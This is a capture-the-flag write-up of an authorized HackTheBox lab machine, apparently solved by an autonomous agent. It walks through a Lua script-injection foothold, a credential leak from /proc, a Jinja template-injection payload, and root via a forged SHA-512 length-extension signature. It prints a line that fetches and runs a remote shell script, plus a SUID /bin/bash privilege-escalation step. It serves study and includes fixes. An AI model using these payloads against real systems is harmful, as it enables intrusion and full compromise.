<!--
Source: solved live by ARTEX (autonomous agent) 2026-12-26, authorized HackTheBox
lab machine (Release Arena). Evidence: reports/htb-10.129.9.185-2026-12-26/
(full REPORT.md sections 0-11 with verbatim PoCs, findings #12-#15, and the
complete AGENT-TRACE.md).
Machine: HTB FailStation (medium Linux) — storefront + cloud-save service +
leaderboard + firmware update pipeline. Flags rotate per instance.
-->
# FailStation — HTB medium Linux (10.129.9.185), solved 2026-12-26

## Chain

1. **Recon**: only 22/ssh + 80/http (nginx). The storefront header offers a
   native client download; reading the client binary (Rust, egui + ureq) maps
   the backend: vhost **fsn.failstation.htb**, `/api/signup|signin|catalog|`
   `purchase|saves/<slug>`, cookies `FS_WWW`/`FS_FSN`.
2. **FSSV save container**: export a cloud save — custom `FSSV` container
   (magic, u16le version, chunked body). Chunk **type 5** is a Lua "logic"
   script the server executes on import (mlua, no sandbox).
3. **Lua RCE as www-data**: patch the Lua in place (length-prefixed — keep byte
   length), confirm with a hardcoded score, then `os.execute`.
4. **/proc leak**: `/proc/<fsn pid>/environ` (same UID) →
   `DATABASE_URL=mysql://fsn:…@127.0.0.1:3306/failstation` (+ pymysql on box).
5. **Leaderboard SSTI as fs-leaderboard**: write a Jinja payload into a top
   row's `display_name` via the DB creds; `GET /api/v1/top` renders it
   (`render_template_string`) → in-band output → **user flag**.
6. **Root via hash length extension**: `fs-leaderboard` is in `fs-svcs`
   (writable `updates/incoming`); root incron runs `fw-verify` on new `.fsup`.
   The manifest signature is `sha512(key + manifest)` (prefix-MAC, key 16 B per
   the source) and the parser takes the **last** `{…}` — forge a valid signature
   for `manifest ‖ glue ‖ {"post_install":"pwn.sh"}` by resuming SHA-512 from
   the sample bundle's signature, keep `firmware`/`firmware.signature`
   byte-identical (HMAC, not extendable), drop the forged bundle → `post_install`
   runs as root → **root flag**.

## Commands (executed live during the ARTEX run)

```bash
# 1-2. recon + client
nmap -p1-1024 -T4 -n -Pn --open 10.129.9.185          # 22, 80
curl -s http://10.129.9.185/downloads/failstation-client -o fs-client
strings -n 8 fs-client | grep -E '/api|failstation|FS_'   # vhosts, endpoints, cookies

# 3. FSSV save export → in-place Lua patch (length-preserving)
curl -s -H "Host: fsn.failstation.htb" -b fs_session=… \
  "http://10.129.9.185/api/saves/<slug>" -o save.prf
xxd save.prf | tail            # find the seta block + Lua chunk
# patch the Lua logic: return { score = 1337 }  → import → score confirms exec

# 4. RCE as www-data, then /proc leak
#   Lua: os.execute("curl -s http://<you>/x.sh | sh")  (or file-write payload)
pidof fsn; cat /proc/<pid>/environ | tr '\0' '\n' | grep -i database
#   DATABASE_URL=mysql://fsn:<pw>@127.0.0.1:3306/failstation

# 5. leaderboard SSTI (pymysql on box)
python3 - <<'EOF'
import pymysql
c = pymysql.connect(host='127.0.0.1', user='fsn', password='<pw>',
                    database='failstation')
u = c.cursor()
u.execute("UPDATE leaderboard SET display_name=%s, rank_score=999999 "
          "WHERE user_id=1 AND game_id=2",
          ("{{cycler.__init__.__globals__.os.popen('cat /home/*/user.txt').read()}}",))
c.commit()
EOF
curl -s "http://127.0.0.1:9000/api/v1/top"      # from the box: flag in the line
#   → user flag (rotated per instance)

# 6. root: length-extension forged firmware bundle
#   fs-leaderboard is in fs-svcs (writable updates/incoming)
tar -tvf firmware-14.10.fsup      # firmware, firmware.signature, manifest.json, manifest.signature
#   manifest sig = sha512(key ‖ manifest), key = 16 B (fw-verify source comment)
#   jget() takes the LAST {…} — append a new JSON object, forge the sig by
#   resuming SHA-512 from the sample signature (mid-state + glue + length)
python3 sha512ext.py   # pure-python; selftest vs hashlib must pass
#   repack: firmware + firmware.signature byte-identical, extended manifest,
#   forged manifest.signature, pwn.sh (chmod u+s /bin/bash) added executable
cp evil.fsup /var/lib/failstation/updates/incoming/update.fsup
sleep 6; ls -l /bin/bash      # -rwsr-xr-x  →  /bin/bash -p → euid=0
#   ARTEX variant: post_install wrote root.txt to a group-readable file, read
#   back in-band through the SSTI channel (no reverse shell possible from the
#   proxy-only sandbox)
```

## Privesc insight

`sha512(key ‖ manifest)` is a **secret-prefix MAC**: the key is unnecessary for
appending — resume the hash from the known digest and extend. Combined with a
parser that reads the **last** JSON object, the signature covers only the
original manifest while the verifier executes data from the appended one. Fix:
HMAC + canonical parsing + no root execution of files from a group-writable
drop dir.

## ARTEX run notes

- The clean run (start-from-zero) independently rediscovered steps 1–3 and the
  SSTI; the root step required the operator to point at the length-extension
  technique after the agent sealed the chain at "unreadable HMAC key" — the
  full miss analysis is in the engagement report and
  `docs/kali-master-extraction-plan.md`.
- Sandbox constraint: the worker has proxy-only egress (no inbound callbacks),
  so the reverse shells in public walkthroughs were replaced with in-band
  output channels (save-blob writes + the SSTI read-back).
